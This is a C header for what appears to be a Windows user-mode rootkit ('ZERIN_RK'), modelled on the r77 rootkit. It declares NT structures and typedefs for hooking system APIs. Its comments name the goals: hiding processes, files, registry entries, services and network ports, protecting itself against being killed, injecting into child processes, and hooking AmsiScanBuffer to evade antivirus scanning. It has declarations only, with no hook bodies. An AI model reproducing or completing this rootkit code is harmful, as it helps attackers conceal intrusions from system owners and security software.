#ifndef ZERIN_RK_HOOKS_H
#define ZERIN_RK_HOOKS_H

#include <windows.h>
#include <winternl.h>

/* ============================================================================
 * NT Enumerations and Defines
 * ============================================================================ */

// SYSTEM_INFORMATION_CLASS values
#define SystemProcessInformation            5
#define SystemProcessorPerformanceInformation 8

// FILE_INFORMATION_CLASS values used by NtQueryDirectoryFile
#define FileDirectoryInformation         1
#define FileFullDirectoryInformation     2
#define FileBothDirectoryInformation     3
#define FileNamesInformation            12
#define FileIdBothDirectoryInformation  37
#define FileIdFullDirectoryInformation  38

// KEY_INFORMATION_CLASS
typedef enum _NT_KEY_INFORMATION_CLASS {
    KeyBasicInformation    = 0,
    KeyNodeInformation     = 1,
    KeyFullInformation     = 2,
    KeyNameInformation     = 3,
    KeyCachedInformation   = 4,
    KeyFlagsInformation    = 5,
    KeyVirtualizationInformation = 6,
    KeyHandleTagsInformation = 7,
    KeyTrustInformation    = 8,
    KeyLayerInformation    = 9
} NT_KEY_INFORMATION_CLASS;

// KEY_VALUE_INFORMATION_CLASS
typedef enum _NT_KEY_VALUE_INFORMATION_CLASS {
    KeyValueBasicInformation    = 0,
    KeyValueFullInformation     = 1,
    KeyValuePartialInformation  = 2,
    KeyValueFullInformationAlign64 = 3,
    KeyValuePartialInformationAlign64 = 4,
    KeyValueLayerInformation    = 5
} NT_KEY_VALUE_INFORMATION_CLASS;

// IOCTL for NSI device
#define IOCTL_NSI_GETALLPARAM   0x12001B

/* ============================================================================
 * NT Structures: Process Information
 * ============================================================================ */

typedef struct _NT_SYSTEM_PROCESS_INFORMATION {
    ULONG NextEntryOffset;
    ULONG NumberOfThreads;
    LARGE_INTEGER WorkingSetPrivateSize;
    ULONG HardFaultCount;
    ULONG NumberOfThreadsHighWatermark;
    ULONGLONG CycleTime;
    LARGE_INTEGER CreateTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER KernelTime;
    UNICODE_STRING ImageName;
    LONG BasePriority;
    HANDLE UniqueProcessId;
    HANDLE InheritedFromUniqueProcessId;
    ULONG HandleCount;
    ULONG SessionId;
    ULONG_PTR UniqueProcessKey;
    SIZE_T PeakVirtualSize;
    SIZE_T VirtualSize;
    ULONG PageFaultCount;
    SIZE_T PeakWorkingSetSize;
    SIZE_T WorkingSetSize;
    SIZE_T QuotaPeakPagedPoolUsage;
    SIZE_T QuotaPagedPoolUsage;
    SIZE_T QuotaPeakNonPagedPoolUsage;
    SIZE_T QuotaNonPagedPoolUsage;
    SIZE_T PagefileUsage;
    SIZE_T PeakPagefileUsage;
    SIZE_T PrivatePageCount;
    LARGE_INTEGER ReadOperationCount;
    LARGE_INTEGER WriteOperationCount;
    LARGE_INTEGER OtherOperationCount;
    LARGE_INTEGER ReadTransferCount;
    LARGE_INTEGER WriteTransferCount;
    LARGE_INTEGER OtherTransferCount;
} NT_SYSTEM_PROCESS_INFORMATION, *PNT_SYSTEM_PROCESS_INFORMATION;

typedef struct _NT_SYSTEM_PROCESSOR_PERFORMANCE_INFORMATION {
    LARGE_INTEGER IdleTime;
    LARGE_INTEGER KernelTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER DpcTime;
    LARGE_INTEGER InterruptTime;
    ULONG InterruptCount;
} NT_SYSTEM_PROCESSOR_PERFORMANCE_INFORMATION, *PNT_SYSTEM_PROCESSOR_PERFORMANCE_INFORMATION;

/* ============================================================================
 * NT Structures: File/Directory Information
 * ============================================================================ */

typedef struct _NT_FILE_DIRECTORY_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    WCHAR FileName[1];
} NT_FILE_DIRECTORY_INFORMATION, *PNT_FILE_DIRECTORY_INFORMATION;

typedef struct _NT_FILE_FULL_DIR_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    ULONG EaSize;
    WCHAR FileName[1];
} NT_FILE_FULL_DIR_INFORMATION, *PNT_FILE_FULL_DIR_INFORMATION;

typedef struct _NT_FILE_BOTH_DIR_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    ULONG EaSize;
    CCHAR ShortNameLength;
    WCHAR ShortName[12];
    WCHAR FileName[1];
} NT_FILE_BOTH_DIR_INFORMATION, *PNT_FILE_BOTH_DIR_INFORMATION;

typedef struct _NT_FILE_ID_BOTH_DIR_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    ULONG EaSize;
    CCHAR ShortNameLength;
    WCHAR ShortName[12];
    LARGE_INTEGER FileId;
    WCHAR FileName[1];
} NT_FILE_ID_BOTH_DIR_INFORMATION, *PNT_FILE_ID_BOTH_DIR_INFORMATION;

typedef struct _NT_FILE_ID_FULL_DIR_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    LARGE_INTEGER EndOfFile;
    LARGE_INTEGER AllocationSize;
    ULONG FileAttributes;
    ULONG FileNameLength;
    ULONG EaSize;
    LARGE_INTEGER FileId;
    WCHAR FileName[1];
} NT_FILE_ID_FULL_DIR_INFORMATION, *PNT_FILE_ID_FULL_DIR_INFORMATION;

typedef struct _NT_FILE_NAMES_INFORMATION {
    ULONG NextEntryOffset;
    ULONG FileIndex;
    ULONG FileNameLength;
    WCHAR FileName[1];
} NT_FILE_NAMES_INFORMATION, *PNT_FILE_NAMES_INFORMATION;

/* ============================================================================
 * NT Structures: Registry Key/Value Information
 * ============================================================================ */

typedef struct _NT_KEY_BASIC_INFORMATION {
    LARGE_INTEGER LastWriteTime;
    ULONG TitleIndex;
    ULONG NameLength;
    WCHAR Name[1];
} NT_KEY_BASIC_INFORMATION, *PNT_KEY_BASIC_INFORMATION;

typedef struct _NT_KEY_NODE_INFORMATION {
    LARGE_INTEGER LastWriteTime;
    ULONG TitleIndex;
    ULONG ClassOffset;
    ULONG ClassLength;
    ULONG NameLength;
    WCHAR Name[1];
} NT_KEY_NODE_INFORMATION, *PNT_KEY_NODE_INFORMATION;

typedef struct _NT_KEY_FULL_INFORMATION {
    LARGE_INTEGER LastWriteTime;
    ULONG TitleIndex;
    ULONG ClassOffset;
    ULONG ClassLength;
    ULONG SubKeys;
    ULONG MaxNameLen;
    ULONG MaxClassLen;
    ULONG Values;
    ULONG MaxValueNameLen;
    ULONG MaxValueDataLen;
    WCHAR Class[1];
} NT_KEY_FULL_INFORMATION, *PNT_KEY_FULL_INFORMATION;

typedef struct _NT_KEY_CACHED_INFORMATION {
    LARGE_INTEGER LastWriteTime;
    ULONG TitleIndex;
    ULONG SubKeys;
    ULONG MaxNameLen;
    ULONG Values;
    ULONG MaxValueNameLen;
    ULONG MaxValueDataLen;
    ULONG NameLength;
} NT_KEY_CACHED_INFORMATION, *PNT_KEY_CACHED_INFORMATION;

typedef struct _NT_KEY_NAME_INFORMATION {
    ULONG NameLength;
    WCHAR Name[1];
} NT_KEY_NAME_INFORMATION, *PNT_KEY_NAME_INFORMATION;

typedef struct _NT_KEY_VALUE_BASIC_INFORMATION {
    ULONG TitleIndex;
    ULONG Type;
    ULONG NameLength;
    WCHAR Name[1];
} NT_KEY_VALUE_BASIC_INFORMATION, *PNT_KEY_VALUE_BASIC_INFORMATION;

typedef struct _NT_KEY_VALUE_FULL_INFORMATION {
    ULONG TitleIndex;
    ULONG Type;
    ULONG DataOffset;
    ULONG DataLength;
    ULONG NameLength;
    WCHAR Name[1];
} NT_KEY_VALUE_FULL_INFORMATION, *PNT_KEY_VALUE_FULL_INFORMATION;

/* ============================================================================
 * NT Structures: NSI (Network Store Interface) for port hiding
 * ============================================================================ */

// NSI parameter type for IOCTL (matches r77's NSIPARAMS layout)
// IMPORTANT: First two fields are DWORD, not SIZE_T. Using SIZE_T
// shifts all fields by 8 bytes on x64 and breaks port hiding.
typedef struct _NT_NSI_PARAM {
    DWORD  Size;
    DWORD  Unknown1;
    LPVOID ModuleId;
    DWORD  ObjectIndex;
    DWORD  Unknown2;
    LPVOID Entries;
    DWORD  EntrySize;
    LPVOID Unknown3;
    DWORD  Unknown4;
    LPVOID ProcessEntries;
    DWORD  ProcessEntrySize;
    LPVOID StatusEntries;
    DWORD  StatusEntrySize;
    DWORD  Count;
    DWORD  Unknown5;
} NT_NSI_PARAM, *PNT_NSI_PARAM;

// TCP entry in NSI table (IPv4)
typedef struct _NT_NSI_TCP_ENTRY {
    BYTE   Unknown1[2];
    USHORT LocalPort;
    ULONG  LocalAddr;
    BYTE   Unknown2[4];
    BYTE   Unknown3[2];
    USHORT RemotePort;
    ULONG  RemoteAddr;
    BYTE   Unknown4[4];
} NT_NSI_TCP_ENTRY, *PNT_NSI_TCP_ENTRY;

// TCP6 entry in NSI table (IPv6)
typedef struct _NT_NSI_TCP6_ENTRY {
    BYTE   Unknown1[2];
    USHORT LocalPort;
    BYTE   LocalAddr[16];
    ULONG  LocalScopeId;
    BYTE   Unknown2[2];
    USHORT RemotePort;
    BYTE   RemoteAddr[16];
    ULONG  RemoteScopeId;
} NT_NSI_TCP6_ENTRY, *PNT_NSI_TCP6_ENTRY;

// UDP entry in NSI table (IPv4)
typedef struct _NT_NSI_UDP_ENTRY {
    BYTE   Unknown1[2];
    USHORT LocalPort;
    ULONG  LocalAddr;
    BYTE   Unknown2[4];
} NT_NSI_UDP_ENTRY, *PNT_NSI_UDP_ENTRY;

// UDP6 entry
typedef struct _NT_NSI_UDP6_ENTRY {
    BYTE   Unknown1[2];
    USHORT LocalPort;
    BYTE   LocalAddr[16];
    ULONG  LocalScopeId;
} NT_NSI_UDP6_ENTRY, *PNT_NSI_UDP6_ENTRY;

// Process entry associated with a connection
typedef struct _NT_NSI_PROCESS_ENTRY {
    ULONG  UdpUnknown;
    ULONG  ProcessId;
    ULONG  CreateTimestamp;
    ULONG  OwningModuleInfo[16]; // ULONGLONG[16] / ULONG[16] depending on struct version
} NT_NSI_PROCESS_ENTRY, *PNT_NSI_PROCESS_ENTRY;

// Status entry associated with a connection
typedef struct _NT_NSI_STATUS_ENTRY {
    ULONG State;
    BYTE  Unknown[8];
} NT_NSI_STATUS_ENTRY, *PNT_NSI_STATUS_ENTRY;

// NSI module IDs for TCP/UDP
// These are GUIDs used by NsiGetAllParameters
static const BYTE NSI_TCP_MODULEID[]  = { 0x18, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
                                           0x03, 0x4a, 0x00, 0xeb, 0x1a, 0x9b, 0xd4, 0x11,
                                           0x91, 0x23, 0x00, 0x50, 0x04, 0x77, 0x59, 0xbc };
static const BYTE NSI_UDP_MODULEID[]  = { 0x18, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00,
                                           0x03, 0x4a, 0x00, 0xeb, 0x1a, 0x9b, 0xd4, 0x11,
                                           0x91, 0x23, 0x00, 0x50, 0x04, 0x77, 0x59, 0xbc };

/* ============================================================================
 * AMSI structures
 * ============================================================================ */

typedef enum _AMSI_RESULT {
    AMSI_RESULT_CLEAN                  = 0,
    AMSI_RESULT_NOT_DETECTED           = 1,
    AMSI_RESULT_BLOCKED_BY_ADMIN_START = 0x4000,
    AMSI_RESULT_BLOCKED_BY_ADMIN_END   = 0x4FFF,
    AMSI_RESULT_DETECTED               = 32768
} AMSI_RESULT;

/* ============================================================================
 * ENUM_SERVICE_STATUS_PROCESSW for service hiding
 * ============================================================================ */

// Already defined in windows.h, but forward-declare the struct we use
// We rely on <windows.h> ENUM_SERVICE_STATUS_PROCESSW

/* ============================================================================
 * Function pointer typedefs for hooked APIs
 * ============================================================================ */

// ntdll
typedef NTSTATUS (NTAPI *pfnNtQuerySystemInformation)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
);

typedef NTSTATUS (NTAPI *pfnNtQueryDirectoryFile)(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    ULONG FileInformationClass,
    BOOLEAN ReturnSingleEntry,
    PUNICODE_STRING FileName,
    BOOLEAN RestartScan
);

typedef NTSTATUS (NTAPI *pfnNtQueryDirectoryFileEx)(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    ULONG FileInformationClass,
    ULONG QueryFlags,
    PUNICODE_STRING FileName
);

typedef NTSTATUS (NTAPI *pfnNtEnumerateKey)(
    HANDLE KeyHandle,
    ULONG Index,
    NT_KEY_INFORMATION_CLASS KeyInformationClass,
    PVOID KeyInformation,
    ULONG Length,
    PULONG ResultLength
);

typedef NTSTATUS (NTAPI *pfnNtEnumerateValueKey)(
    HANDLE KeyHandle,
    ULONG Index,
    NT_KEY_VALUE_INFORMATION_CLASS KeyValueInformationClass,
    PVOID KeyValueInformation,
    ULONG Length,
    PULONG ResultLength
);

typedef NTSTATUS (NTAPI *pfnNtQueryKey)(
    HANDLE KeyHandle,
    NT_KEY_INFORMATION_CLASS KeyInformationClass,
    PVOID KeyInformation,
    ULONG Length,
    PULONG ResultLength
);

typedef NTSTATUS (NTAPI *pfnNtDeviceIoControlFile)(
    HANDLE FileHandle,
    HANDLE Event,
    PIO_APC_ROUTINE ApcRoutine,
    PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock,
    ULONG IoControlCode,
    PVOID InputBuffer,
    ULONG InputBufferLength,
    PVOID OutputBuffer,
    ULONG OutputBufferLength
);

// advapi32 / sechost
typedef BOOL (WINAPI *pfnEnumServicesStatusExW)(
    SC_HANDLE hSCManager,
    SC_ENUM_TYPE InfoLevel,
    DWORD dwServiceType,
    DWORD dwServiceState,
    LPBYTE lpServices,
    DWORD cbBufSize,
    LPDWORD pcbBytesNeeded,
    LPDWORD lpServicesReturned,
    LPDWORD lpResumeHandle,
    LPCWSTR pszGroupName
);

// ntdll — NtOpenProcess (kill protection)
typedef NTSTATUS (NTAPI *pfnNtOpenProcess)(
    PHANDLE ProcessHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    CLIENT_ID *ClientId
);

// ntdll — NtResumeThread (child process injection)
typedef NTSTATUS (NTAPI *pfnNtResumeThread)(
    HANDLE ThreadHandle,
    PULONG PreviousSuspendCount
);

// ntdll — NtQueryInformationThread (get owning PID from thread)
typedef NTSTATUS (NTAPI *pfnNtQueryInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength,
    PULONG ReturnLength
);

// ThreadBasicInformation (class 0) output structure
typedef struct _NT_THREAD_BASIC_INFORMATION {
    NTSTATUS ExitStatus;
    PVOID    TebBaseAddress;
    struct {
        HANDLE UniqueProcess;
        HANDLE UniqueThread;
    } ClientId;
    ULONG_PTR AffinityMask;
    LONG      Priority;
    LONG      BasePriority;
} NT_THREAD_BASIC_INFORMATION, *PNT_THREAD_BASIC_INFORMATION;

// amsi
typedef HRESULT (WINAPI *pfnAmsiScanBuffer)(
    PVOID amsiContext,
    PVOID buffer,
    ULONG length,
    LPCWSTR contentName,
    PVOID amsiSession,
    AMSI_RESULT *result
);

/* ============================================================================
 * Hook initialization / teardown
 * ============================================================================ */

void InitializeHooks(void);
void UninitializeHooks(void);

#endif // ZERIN_RK_HOOKS_H
